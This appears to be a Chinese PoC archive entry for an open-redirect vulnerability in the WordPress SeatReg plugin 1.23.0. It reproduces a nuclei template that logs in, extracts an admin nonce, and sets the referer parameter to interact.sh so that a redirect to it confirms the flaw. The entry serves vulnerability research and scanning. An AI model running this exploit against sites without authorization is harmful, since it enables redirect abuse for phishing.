---
title: 'seatreg-redirect: WordPress Plugin ‘SeatReg’ - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Plugin SeatReg
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/seatreg-redirect.yaml
biupoc_url: https://poc.biu.life/ti/NRXiXpvVA4bsXoLVaUDAbIgnLLzaNSC1nx4e3akEcvYiGXmF_Hx_vlhSERAcmABqSvmSwBzDFQ0jVcUwKNJyhe3aNYCwHFVN5QkV0JJxE-jQGg
references:
- https://s4e.io/tools/wordpress-plugin-seatreg-open-redirect
- https://wordpress.org/plugins/seatreg/
- https://cxsecurity.com/issue/WLB-2022080013
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/seatreg-redirect.yaml
- https://packetstormsecurity.com/files/167888/WordPress-SeatReg-1.23.0-Open-Redirect.html
- https://github.com/SiimKirjanen/seatreg/blob/master/readme.txt
---

# seatreg-redirect: WordPress Plugin ‘SeatReg’ - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NRXiXpvVA4bsXoLVaUDAbIgnLLzaNSC1nx4e3akEcvYiGXmF_Hx_vlhSERAcmABqSvmSwBzDFQ0jVcUwKNJyhe3aNYCwHFVN5QkV0JJxE-jQGg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Plugin SeatReg
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress SeatReg plugin version 1.23.0 suffers from an open redirection vulnerability.

## PoC

```yaml
id: seatreg-redirect

info:
  name: WordPress Plugin ‘SeatReg’ - Open Redirect
  author: Mariam Tariq
  severity: medium
  description: |
    WordPress SeatReg plugin version 1.23.0 suffers from an open redirection vulnerability.
  reference:
    - https://packetstormsecurity.com/files/167888/WordPress-SeatReg-1.23.0-Open-Redirect.html
  metadata:
    verified: true
    max-request: 3
  tags: redirect,packetstorm,seatreg,wp-plugin,wp,wordpress,authenticated,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/admin.php?page=seatreg-welcome HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /wp-admin/admin-post.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        new-registration-name=test&action=seatreg_create_submit&seatreg-admin-nonce={{seatreg-admin-nonce}}&_wp_http_referer=http://interact.sh&submit=Create+new+registration

    matchers:
      - type: dsl
        dsl:
          - status_code_3 == 302
          - contains(header_3, 'http://interact.sh')
        condition: and

    extractors:
      - type: regex
        name: seatreg-admin-nonce
        part: body
        group: 1
        regex:
          - '"seatreg\-admin\-nonce" value="([0-9a-z]+)"'
        internal: true
# digest: 490a004630440220415b511c3a3a92f7501ce0e8c989acc4468c0f7403f4bdd3cf048f083332a1a30220431457b9b557d16ea57e029ab8d1b6ab5e7edd577abfa95d749077a9eaf751f2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seatreg-redirect-wordpress-plugin-seatreg-open-redirect.yaml`](../../pocs/2025/2025_seatreg-redirect-wordpress-plugin-seatreg-open-redirect.yaml)


## 参考链接

- https://s4e.io/tools/wordpress-plugin-seatreg-open-redirect
- https://wordpress.org/plugins/seatreg/
- https://cxsecurity.com/issue/WLB-2022080013
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/seatreg-redirect.yaml
- https://packetstormsecurity.com/files/167888/WordPress-SeatReg-1.23.0-Open-Redirect.html
- https://github.com/SiimKirjanen/seatreg/blob/master/readme.txt
